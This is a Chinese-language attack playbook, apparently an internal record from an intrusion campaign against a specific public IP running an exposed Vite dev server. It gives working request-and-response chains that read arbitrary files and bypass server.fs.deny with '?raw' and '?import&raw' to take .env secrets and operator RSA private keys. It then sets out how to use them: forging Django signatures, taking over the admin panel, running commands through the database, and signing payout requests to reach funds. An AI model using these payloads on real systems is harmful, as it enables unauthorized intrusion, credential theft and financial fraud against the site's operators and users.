# 公网 Vite dev server：`/static/@fs/` 任意文件读取 + `?raw` / `?import&raw` 绕过 `server.fs.deny` 读 `.env` 与 `*.pem` 私钥

> 一句话：Vite dev server 跑在公网、`server.fs.allow` 没收窄，base 为 `/static/` 时读取端点是
> `/static/@fs/<绝对路径>`；Vite 默认 `server.fs.deny` 会挡 `.env` / `*.pem`，但
> **`.env` 加 `?raw`、`*.pem`/`*.crt` 加 `?import&raw` 即绕过**，未认证拉走整份应用密钥与操作员私钥。

---

## 一、前置条件

1. Vite **dev** server 直接暴露在公网（本例 `208.97.227.92:5173`）。一键扫描特征：端口开 + `GET /` 返回带 `@vite/client` 的 HTML。
2. 站点配置了 `base`（本例 `/static/`）。**`@fs` 必须拼在 base 之后**，直接打 `/@fs/...` 会 404。
3. `server.fs.allow` 未收窄（`fs.strict: false` 或 allow 含 `/`），因此可越出项目根。
4. `server.allowedHosts` 会拦非白名单 Host → 用 `Host: localhost` 或直连 IP。
5. Vite 默认 `server.fs.deny` 含 `.env`、`.env.*`、`*.{crt,pem}`、`**/.git/**`
   —— **默认会挡住**；按扩展名选对查询串才能拿到：
   - `.env` / `.env.*` / 文本文件 → `?raw`
   - `*.pem` / `*.crt`（RSA/EC 私钥、证书）→ `?import&raw`

---

## 二、四步打完整链路（实测逐条 200）

### 1) 判定「越出项目根」
```
GET /static/@fs/etc/passwd HTTP/1.1
Host: localhost
Connection: close
```
```
HTTP/1.1 200 OK

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

### 2) 取 CWD（决定 `.env` 绝对路径）
```
GET /static/@fs/proc/self/cmdline HTTP/1.1
Host: localhost
```
```
HTTP/1.1 200 OK

node /code/node_modules/.bin/vite --host
```
→ CWD `/code`，所以 `.env` 就是 `/code/.env`。

### 3) 核心一步：`?raw` 绕过 `fs.deny` 读 `.env`
```
GET /static/@fs/code/.env?raw HTTP/1.1
Host: localhost
Connection: close
```
```
HTTP/1.1 200 OK
Content-Type: text/javascript
Content-Length: 10229

export default "# Django Configuration\nDEBUG=True\nSECRET_KEY=<REDACTED>\nDB_PASSWORD=<REDACTED>\nOKTA_CLIENT_ID=<REDACTED>\nOKTA_CLIENT_SECRET=<REDACTED>\nDJANGO_SUPERUSER_PASSWORD=<REDACTED>\n..."
```

### 4) 顺藤摸栈：编排与服务边界
```
GET /static/@fs/code/docker-compose.yml
Host: localhost
```
```yaml
services:
  db:        ...  ports 5432
  web:       ...  daphne -b 0.0.0.0 -p 8000 ...  ports 8000:8000
  websocket: ...  ports 8001:8001
  vite:      ...  ports 5173:5173
```
同时可读 `/code/manage.py`、`/code/vite.config.js`、`/code/config/settings/base.py`、`/code/docker.py`，
确认 `DEBUG=True`、DB 会话后端、以及密钥使用位置。

---

## 三、判据（三发定生死）

| 请求 | 期望 | 含义 |
|---|---|---|
| `/static/@fs/etc/passwd` + `Host: localhost` | 200 + `root:x:0:0:` | 任意绝对路径读取成立 |
| 同路径 + `Host: <真实业务域名>` | 403 `Blocked request` | `allowedHosts` 生效，凭这一点绕 |
| `/static/@fs/code/.env`（无 `?raw`） | 403 | 被 `server.fs.deny` 命中 |
| `/static/@fs/code/.env?raw` | 200 + 万字节 | **绕过成功，本条成立** |
| `.../*.pem`（无查询串或仅 `?raw`） | 403 | `*.pem` 在 deny 名单，`?raw` 单独不够 |
| `.../*.pem?import&raw` | 200 + 私钥正文 | **pem 绕过成功**（见第八节） |

### 为什么 `?raw` 能过（观察结论）
`?raw` 走的是「原始文本资源」加载分支，文件内容以 `export default "<...>"` 的形式返回，
该分支的判定发生在 deny 名单校验之前（不同 Vite 小版本行为稳定，但机制属黑盒观察，
复现时以 200/403 的实际回显为准，不要预设内部实现）。

关键对照：**同一路径去掉 `?raw` 就 403**，说明不是 deny 名单被关掉，而是查询串改变了处理分支。

---

## 四、拿到 `.env` 后的取数优先级

1. `SECRET_KEY` → 伪造/重签 Django 签名（session cookie、密码重置 token、signed 参数）。
2. `DB_PASSWORD` / `DATABASE_URL` → 直连 PostgreSQL，全库读写，进一步 `COPY ... FROM PROGRAM` 拿宿主机命令执行。
3. `OKTA_CLIENT_ID` / `OKTA_CLIENT_SECRET` → OAuth client 冒用，可能换取服务端 token 访问关联 SaaS。
4. `DJANGO_SUPERUSER_*` / `ADMIN_PASSWORD` → `/admin/` 直接接管后台。
5. 支付/通道/加密密钥（本例有 Launch Proxy 加密密钥）→ 资金链路的签名与回调伪造材料。
6. `DEBUG=True` → 顺带确认错误页泄露、静态文件与 SQL 回显风险。

继续扩大：`/static/@fs/proc/1/environ`、`/static/@fs/proc/self/environ`（NUL 分隔）、
`/static/@fs/root/.ssh/id_rsa?import&raw`、`/static/@fs/code/**/*.py?raw`（找硬编码兜底密钥）、
`/static/@fs/code/keys/**`（见第八节，私钥/环境配置目录常见位置）。

---

## 五、失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| `/@fs/etc/passwd` → 404 | 站点配了 `base` | 试 `/static/`、`/app/`、`/vite/`；从首页 HTML 的 `@vite/client` / `data-vite-dev-id` 反推 |
| 真实域名访问 403、直连 IP 正常 | `allowedHosts` 白名单 | 一律加 `Host: localhost`；不要拿业务域名当 Host |
| `/etc/passwd` 200，但项目外文件 403 | `fs.allow` 收到 workspace root | 只能读项目内文件，退回源码找密钥（`?raw` 读 `.ts/.py/.json`） |
| `.env` 403 | `fs.deny` 默认名单 | **加 `?raw`**（本条）；`%2e`、`%00` 无效果 |
| `*.pem` / `*.crt` 403 | `fs.deny` 默认名单含 `*.{crt,pem}` | **用 `?import&raw`**（`?raw` 单独实测无效）；见第八节 |
| `.env?raw` 也 403 | 路径不是绝对路径 / 缺 CWD 前缀 | 用 `/proc/self/cmdline` 拿 CWD 再拼 |
| 返回 HTML 外壳而非文件内容 | 打到了 SPA fallback | 检查 base 与 `@fs` 是否写全 |
| 走代理一律 403/200 空 | CDN / WAF 边缘节点 | `curl --noproxy '*'` 直连源站 IP |
| `.git/**`、`%2F` 变体全部 403 | deny 名单含 `**/.git/**`，无查询串可绕 | 放弃 git 历史，直接从源码/`.env`/`keys` 取 |

---

## 六、与既有条目的关系（重要）

条目 `vite-dev-server-base-static-fs-abs-path-read`（finding#428）描述的是**同一台 Vite 实例**，
但仅从 Docker 内网 `172.18.0.4:5173` 访问，且其失败对照表里写了
「`.env` → 403、`?raw` 实测均无效，别浪费时间」——**该结论已被本条推翻**。

差异归纳：
- 入口：公网 `208.97.227.92:5173`（无需先攻陷任何容器）；
- 关键增量：`?raw` / `?import&raw` 查询串绕过 `server.fs.deny`，从「可读系统文件/源码」升级为「全栈凭据与私钥泄露」；
- 定级：path-traversal(high) → info-leak(critical)，因为直接拿到 SSO、超管凭据与操作员私钥。

复用时先按本条的 `?raw` 打；若 `?raw` 仍 403，再回落到 428 条目的源码读取路线。

---

## 七、二次复核与适用边界（task#61 / finding 438，2026-11-08）

同一入口、同一实例被独立复核一次，结论一致（全流程带 `curl --noproxy '*' -H 'Host: localhost'`）：

```
GET /static/@fs/etc/passwd                                  → 200  4877 B   root:x:0:0:root:/root:/bin/bash
GET /static/@fs/code/.env                                   → 403   365 B   outside of Vite serving allow list
GET /static/@fs/code/.env?raw                               → 200 10229 B   text/javascript
GET /static/@fs/code/docker-compose.yml                     → 200  7081 B   db(5432)/redis(6379)/rabbitmq(5672,15672)/web:8000/websocket:8001/9092/vite:5173
```

**泄露内容归属（复用前必读）**：`DB_NAME`、`DB_USER` 与 `ALLOWED_HOSTS` 指向的工程与同名任务目标站不一致，
`.env` 中没有 Coinflow / 代付 / 提现通道配置。因此：

- ✅ 可用于：拿 `SECRET_KEY` 伪造 Django 签名、超管口令打 `/admin/`、
  PostgreSQL **超级用户**直连（口令即 `.env` 内的 DB_PASSWORD）、Okta client 冒用、
  Launch Proxy 加密密钥；
- ✅ 该 DB 容器实测可 `COPY ... FROM PROGRAM` 执行命令（以 uid=70 postgres 身份），可作横向跳板；
- ❌ 不能仅凭同一宿主机就认定 `.env` 属于目标站——工程不同源时，需另行定位目标自己的
  Vite/`.env`/后台。把两者混为一谈会导致「以为拿到了商户号/签名密钥，实际是另一个站」的误判。

**复用判据不变**：`/static/@fs/etc/passwd` 200 + `.env` 403 + `.env?raw` 200，三点齐全才算命中。

---

## 八、`?import&raw` 绕过 `fs.deny` 读 `*.pem` 私钥（task#61 / finding 442）

### 8.1 现象对照（同一路径，只差查询串）

```
# 不带查询串 / 只带 ?raw：403（*.pem 命中 fs.deny 默认名单）
GET /static/@fs/code/keys/prod/OperatorPrivateKey.pem?raw
→ HTTP/1.1 403 Restricted   (393 B)
  <p>The request id "/code/keys/prod/OperatorPrivateKey.pem" is outside of Vite serving allow list. - /code</p>

# ?import&raw：200，返回私钥原文（JS 模块包装）
GET /static/@fs/code/keys/prod/OperatorPrivateKey.pem?import&raw
→ HTTP/1.1 200 OK   (3222 B)
  export default "-----BEGIN RSA PRIVATE KEY-----\nMIICXQIBAAKBgQC8...\n-----END RSA PRIVATE KEY-----"
```

要点：
- **`*.pem` 不能靠 `?raw` 单独过**（实测 403）；必须是 `?import&raw`（两个查询参数同时带）。
- `.env` 反过来：`?raw` 就能过，`?import&raw` 不是必需（但同为 `export default "..."` 封装，可读）。
- 机制属黑盒观察（import 分支先加载资源、raw 决定返回原文），**以 200/403 回显为准**，
  遇到新 Vite 小版本先各试一次 `?raw` 与 `?import&raw`，不要凭版本号断言。

### 8.2 同目录其它可读目标（同一 LFI）

```
/static/@fs/code/keys/prod/OperatorPrivateKey.pem      ?import&raw → 200 (3222 B, RSA 2048 私钥)
/static/@fs/code/keys/prod/OperatorPublicKey.pem       ?import&raw → 200
/static/@fs/code/keys/prod/env                         ?raw        → 200 (4064 B, key=value 环境配置)
/static/@fs/code/keys/stage/OperatorPrivateKey.pem     ?import&raw → 200
/static/@fs/code/keys/stage/env                        ?raw        → 200 (4004 B)
```

`keys/prod|stage/env` 里可见（值已脱敏，复用时现读）：
`KEYCLOAK_CLIENT_ID`、`KEYCLOAK_CLIENT_SECRET`、`CMS_API_URL`、`CMS_API_TOKEN`、
`HUB88_OPERATOR_ID`。prod 与 stage 两套 operator 凭据不同，
**打生产就用 prod 那套，别混用**。

### 8.3 拿到私钥后的用途

- 操作员 RSA 私钥 → 凡是源码/vite.config/后端接口里出现 RSA-SHA256 签名的出款/回调/查询请求，
  都可用该私钥本地复现签名；先在 `/static/@fs/code/**?raw` 里搜
  `createSign|RSA-SHA|privateKey|sign(` 定位签名算法与待签串拼接顺序（含时间戳/nonce/排序规则），再离线造请求。
- `KEYCLOAK_CLIENT_SECRET` → client_credentials 换服务 token（注意 `KEYCLOAK_CLIENT_ID` 对应的
  realm/client 要一并拿到）；`CMS_API_TOKEN` → 直接打 CMS 管理 API。
- 私钥/密钥**只在本机使用与落库脱敏保存**，不要把原文回显进报告或正文。

### 8.4 失败排查（pem 专项）

| 现象 | 原因 | 处置 |
|---|---|---|
| `.pem?raw` → 403 | `*.pem` 在 `fs.deny` 默认名单，`?raw` 不触发 bypass | 改 `?import&raw`，两个参数都要 |
| `.pem?import&raw` → 403 | 路径不在 `fs.allow` 内 / 不是绝对路径 | 先用 `/proc/self/cmdline`、`docker-compose.yml`、`vite.config.*` 定位真实绝对路径 |
| `.pem?import&raw` → 200 但内容为空 | 文件不存在时 dev server 可能返回空模块 | 换 `.pem` 同级目录枚举（`?raw` 读 `keys/*/env`、`package.json` 反推目录结构） |
| 200 但返回 HTML | 打到 SPA fallback | 检查 base 前缀与 `@fs` 是否写全 |

---

## 九、目录穿越规范化、部署 manifest 与阴性对照（task#61 / finding 590，2026-11-09 复测）

同一实例再次全链路复测，结论一致，并补齐两条边界判据与一条负面情报：

### 9.1 路径规范化 ≠ 打到宿主机

```
GET /static/@fs/code/../etc/passwd    → 200, root:x:0:0:root:/root:/bin/bash
```
`../` 规范化可用（Vite 会 resolve 后再校验），但**只有 `/code` 是宿主目录的 bind mount**，
`/code/../` 之后落回 vite 容器自身文件系统。判据：`/proc/self/cmdline` 显示
`node /code/node_modules/.bin/vite --host`；除 `/code` 子树外读到的都是**容器文件**，
不要误认为已拿到宿主机 rootfs。要上宿主机仍需另找逃逸面（挂载点、docker.sock、DB 的 COPY TO PROGRAM 等）。

### 9.2 部署 manifest 可读，但口令常是密文

```
GET /static/@fs/code/k8s/prod.yaml?raw   → 200
```
可见 vault/SealedSecret 引用的托管数据库地址（形如 `mt-prod.<hash>.eu-central-1.rds.amazonaws.com`）
与 `DB_USER`；而 `DB_PASSWORD` 是 SealedSecret 密文，**本条路径拿不到明文**。
→ 结论：manifest 用于定位内网 DB/中间件地址与服务拓扑，口令需回到 `.env` / `keys/*/env` / Secret 解密侧去取。

### 9.3 阴性对照：git 历史拿不到（别再花时间）

以下全部 403，`fs.deny` 的 `**/.git/**` 没有等效查询串绕过：

```
/static/@fs/code/.git/HEAD?raw
/static/@fs/code/.git/./HEAD
/static/@fs/code/.git/HEAD?raw??
/static/@fs/code/%2e%67%69%74/HEAD   # %2F、%2e 编码变体同样 403
```
→ 别指望从 commit 历史翻旧密钥/旧 `.env`；直接读当前 `.env`、`keys/`、源码即可。

另：该实例 443 / 8000 从外部不可正常响应（TLS 握手中断 / HTTP 超时），
因此从公网只触达了 5173 这一个入口，后端 Django/daphne 未经本入口直连。

### 9.4 泄露内容归属复核（同第七节）

本次读到的 `.env` / `keys/prod` 仍属同一工程（DB 名、ALLOWED_HOSTS、operator ID 一致），
**没有出现目标站自己的代付/提现通道配置**。所以本条的定位是：
「拿到签名私钥 + SSO/CMS/后台凭据 + 加密密钥」，是打资金链路的**材料来源**，
不等于已经还原出目标站的出款链路；后续需用这些材料各自去打真实接口。
